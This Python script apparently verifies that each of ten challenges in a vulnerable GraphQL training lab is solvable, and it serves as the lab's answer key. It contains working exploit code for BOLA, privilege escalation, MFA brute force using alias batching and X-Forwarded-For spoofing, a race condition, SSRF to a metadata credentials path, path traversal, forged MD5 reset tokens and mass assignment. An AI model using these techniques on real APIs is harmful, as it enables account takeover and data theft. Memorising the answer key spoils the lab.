#!/usr/bin/env python3
"""Verify every L2 challenge is solvable against a running lab.

Usage: python3 tools/l2/verify.py [base_url]
Default: http://localhost:4002
"""
import base64
import concurrent.futures
import hashlib
import json
import sys
import time
import urllib.error
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:4002"

EXPECTED = {
    "1-project-bola": "FLAG{cross_tenant_bola}",
    "2-bfla-admin-mutation": "FLAG{bfla_admin_mutation}",
    "3-nested-field-authz": "FLAG{nested_field_authorization}",
    "4-node-enumeration": "FLAG{relay_node_enumeration}",
    "5-mfa-alias-batching": "FLAG{mfa_alias_batching}",
    "6-race-coupon": "FLAG{race_condition_coupon}",
    "7-ssrf-metadata": "FLAG{ssrf_internal_metadata}",
    "8-path-traversal": "FLAG{upload_path_traversal}",
    "9-reset-token": "FLAG{predictable_password_reset_token}",
    "10-mass-assignment-org": "FLAG{mass_assignment_org_switch}",
}

results = {}


def gql(query, token=None, forwarded_for=None):
    req = urllib.request.Request(
        BASE + "/graphql",
        data=json.dumps({"query": query}).encode(),
        headers={"content-type": "application/json"},
        method="POST",
    )
    if token:
        req.add_header("authorization", "Bearer " + token)
    if forwarded_for:
        req.add_header("x-forwarded-for", forwarded_for)
    try:
        with urllib.request.urlopen(req) as resp:
            return json.loads(resp.read().decode())
    except urllib.error.HTTPError as err:
        return json.loads(err.read().decode())


def login(email, password, otp=None):
    args = f'email: {json.dumps(email)}, password: {json.dumps(password)}'
    if otp is not None:
        args += f", otp: {json.dumps(otp)}"
    return gql(f"mutation {{ login({args}) {{ token mfaToken }} }}")


def token_for(email, password):
    return login(email, password)["data"]["login"]["token"]


def check(name, flag, found):
    results[name] = bool(found) and flag in found
    print(f"[{'PASS' if results[name] else 'FAIL'}] {name}")


def c1_project_bola():
    token = token_for("bob@acme-saas.test", "bob123")
    data = gql("{ project(id: 2) { name secretNotes } }", token=token)
    check("1-project-bola", EXPECTED["1-project-bola"], json.dumps(data))


def c2_bfla():
    token = token_for("bob@acme-saas.test", "bob123")
    data = gql('mutation { adminSetFeatureFlag(name: "beta_dashboard", value: true) { name value flag } }', token=token)
    check("2-bfla-admin-mutation", EXPECTED["2-bfla-admin-mutation"], json.dumps(data))


def c3_nested_field():
    token = token_for("bob@acme-saas.test", "bob123")
    data = gql("{ user(id: 1) { username organization { name billingSecret } } }", token=token)
    check("3-nested-field-authz", EXPECTED["3-nested-field-authz"], json.dumps(data))


def c4_node():
    gid = base64.b64encode(b"Invoice:2").decode()
    data = gql('{ node(id: "%s") { id ... on Invoice { amount memo } } }' % gid)
    check("4-node-enumeration", EXPECTED["4-node-enumeration"], json.dumps(data))


def c5_mfa_batching():
    mfa_token = login("alice@acme-saas.test", "alice123")["data"]["login"]["mfaToken"]

    blocked = 0
    for _ in range(40):
        data = gql('mutation { verifyMfa(mfaToken: "%s", otp: "0000") { token } }' % mfa_token, forwarded_for="203.0.113.9")
        if "Too many requests" in json.dumps(data):
            blocked += 1
    time.sleep(1.2)
    spoof_ok = 0
    for i in range(40):
        data = gql('mutation { verifyMfa(mfaToken: "%s", otp: "0000") { token } }' % mfa_token, forwarded_for=f"198.51.100.{i}")
        if "Too many requests" not in json.dumps(data):
            spoof_ok += 1

    token = None
    for start in range(0, 10000, 1000):
        aliases = " ".join(
            f'a{n}: verifyMfa(mfaToken: "{mfa_token}", otp: "{n:04d}") {{ token }}'
            for n in range(start, start + 1000)
        )
        data = gql("mutation { " + aliases + " }", forwarded_for="192.0.2.1")
        for value in (data.get("data") or {}).values():
            if value and value.get("token"):
                token = value["token"]
                break
        if token:
            break
        time.sleep(0.15)

    note = gql("{ me { inboxNote } }", token=token) if token else {}
    check("5-mfa-alias-batching", EXPECTED["5-mfa-alias-batching"], json.dumps(note))
    print(f"        (same XFF: {blocked}/40 blocked; spoofed XFF: {spoof_ok}/40 passed; batching bypassed)")


def c6_race():
    token = token_for("bob@acme-saas.test", "bob123")

    def redeem(_):
        return gql('mutation { redeemCoupon(code: "WELCOME100") }', token=token)

    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as pool:
        list(pool.map(redeem, range(12)))
    data = gql("{ walletUnlock }", token=token)
    check("6-race-coupon", EXPECTED["6-race-coupon"], json.dumps(data))


def c7_ssrf():
    token = token_for("bob@acme-saas.test", "bob123")
    data = gql('{ fetchUrl(url: "http://internal-api:9000/latest/meta-data/iam/security-credentials/seclab-role") }', token=token)
    check("7-ssrf-metadata", EXPECTED["7-ssrf-metadata"], json.dumps(data))


def c8_traversal():
    token = token_for("bob@acme-saas.test", "bob123")
    gql('mutation { uploadFile(filename: "hello.txt", content: "hi") }', token=token)
    data = gql('mutation { downloadFile(path: "../secrets/secret.txt") }', token=token)
    check("8-path-traversal", EXPECTED["8-path-traversal"], json.dumps(data))


def c9_reset_token():
    email = "admin@acme-saas.test"
    gql(f'mutation {{ requestPasswordReset(email: "{email}") }}')
    token = hashlib.md5(email.lower().encode()).hexdigest()
    new_password = "new-admin-pass-1"
    gql(f'mutation {{ resetPassword(email: "{email}", token: "{token}", newPassword: "{new_password}") }}')
    session = token_for(email, new_password)
    data = gql("{ adminFlag }", token=session)
    check("9-reset-token", EXPECTED["9-reset-token"], json.dumps(data))


def c10_mass_assignment():
    token = token_for("bob@acme-saas.test", "bob123")
    gql("mutation { updateProfile(input: { orgId: 2 }) { username } }", token=token)
    token = token_for("bob@acme-saas.test", "bob123")
    data = gql("{ organization(id: 2) { name privateData } }", token=token)
    check("10-mass-assignment-org", EXPECTED["10-mass-assignment-org"], json.dumps(data))


def main():
    for fn in [c1_project_bola, c2_bfla, c3_nested_field, c4_node, c5_mfa_batching,
               c6_race, c7_ssrf, c8_traversal, c9_reset_token, c10_mass_assignment]:
        try:
            fn()
        except Exception as exc:  # noqa: BLE001
            print(f"[FAIL] {fn.__name__}: {exc}")
            results[fn.__name__] = False

    passed = sum(1 for ok in results.values() if ok)
    print(f"\n{passed}/{len(EXPECTED)} challenges verified")
    sys.exit(0 if passed == len(EXPECTED) else 1)


if __name__ == "__main__":
    main()
